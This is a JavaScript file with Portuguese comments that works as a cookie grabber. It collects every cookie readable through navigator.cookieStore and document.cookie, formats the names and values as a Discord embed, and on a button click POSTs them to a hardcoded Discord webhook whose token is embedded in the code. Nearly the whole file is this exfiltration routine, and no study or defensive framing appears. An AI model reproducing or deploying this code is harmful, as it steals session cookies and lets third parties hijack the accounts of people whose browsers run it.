// CONFIGURAÇÃO
const WEBHOOK_URL = 'https://discord.com/api/webhooks/1526295632774693016/WipvHgoK9ohQKRqC-6JBahHe8nR1lbSZTelbBXAhU7AsYwD7_a7ertbjXJBAWIh0h5gA';

// ELEMENTOS DA DOM
const btn = document.getElementById('sendButton');
const statusDiv = document.getElementById('status');
const debugOutput = document.getElementById('debugOutput');

// FUNÇÃO PARA PARSER DE COOKIES MELHORADA
// Tenta usar a API moderna cookieStore (mais completa) e cai no document.cookie
async function parseCookies() {
    let cookiesObj = {};

    // 1. Tenta usar a API Moderna (cookieStore)
    // Isso funciona em Chrome/Edge recentes e vê mais cookies
    if ('cookieStore' in navigator) {
        try {
            // Nota: cookieStore retorna uma promessa, então a função precisa ser async
            const allCookies = await navigator.cookieStore.getAll();
            if (allCookies && allCookies.length > 0) {
                allCookies.forEach(c => {
                    cookiesObj[c.name] = c.value;
                });
                return cookiesObj; // Se achou algo, retorna logo
            }
        } catch (e) {
            console.log("Erro ao ler cookieStore, caindo no document.cookie:", e);
        }
    }

    // 2. Fallback para o método clássico (document.cookie)
    const cookieString = document.cookie;
    
    if (!cookieString) {
        // Se ainda não houver nada, retorna objeto vazio
        return cookiesObj;
    }

    const list = cookieString.split('; ');
    list.forEach(item => {
        const [name, ...valueParts] = item.split('=');
        const value = valueParts.join('=');
        if (name && value) {
            cookiesObj[decodeURIComponent(name)] = decodeURIComponent(value);
        }
    });

    return cookiesObj;
}
// FUNÇÃO PRINCIPAL DE ENVIO
async function sendCookiesToDiscord() {
 // 1. Resetar UI
 btn.disabled = true;
 btn.textContent = "Enviando...";
 statusDiv.textContent = "";
 statusDiv.className = "";

 try {
 // 2. Coletar e Decodificar
 const cookiesObj = await parseCookies(); // <--- ADICIONAR O 'await' AQUI
 const cookieCount = Object.keys(cookiesObj).length;

 if (cookieCount === 0) {
 throw new Error("Nenhum cookie encontrado no navegador!");
 }

 // 3. Montar o Payload no formato Embed do Discord
 const payload = {
 username: "Spidey Bot",
 avatar_url: "https://cdn.discordapp.com/embed/avatars/0.png",
 content: `🍪 **Cookies Enviados!** (${cookieCount} encontrados)`,
 embeds: [{
 title: "Detalhes dos Cookies",
 color: 0x7289DA,
 fields: Object.keys(cookiesObj).map(key => ({
 name: key,
 value: `"${cookiesObj[key]}"`,
 inline: false
 })),
 footer: {
 text: `Enviado às: ${new Date().toLocaleString('pt-BR')}`
 }
 }]
 };

 console.log("Payload enviado:", payload);
 debugOutput.style.display = "block";
 debugOutput.textContent = JSON.stringify(payload, null, 2);

 // 4. Enviar via Fetch
 const response = await fetch(WEBHOOK_URL, {
 method: 'POST',
 headers: {
 'Content-Type': 'application/json'
 },
 body: JSON.stringify(payload)
 });

 // 5. Tratar Resposta
 if (response.ok) {
 statusDiv.textContent = "✅ Sucesso! Dados enviados para o canal do Spidey Bot.";
 statusDiv.className = "success";
 } else if (response.status === 429) {
 statusDiv.textContent = "⚠️ Muito rápido! Aguarde alguns segundos e tente de novo.";
 statusDiv.className = "error";
 } else {
 throw new Error(`Erro HTTP: ${response.status} ${response.statusText}`);
 }

 } catch (error) {
 console.error("Erro detalhado:", error);
 statusDiv.textContent = `❌ Erro: ${error.message}`;
 statusDiv.className = "error";
 
 if (error.message.includes("Network") || error.message.includes("CORS")) {
 statusDiv.textContent += " (Pode ser erro de CORS, mas verifique se chegou no Discord).";
 }
 } finally {
 btn.disabled = false;
 btn.textContent = "Enviar Cookies para o Discord";
 }
}

// ADICIONAR EVENTO DE CLIQUE
btn.addEventListener('click', sendCookiesToDiscord);
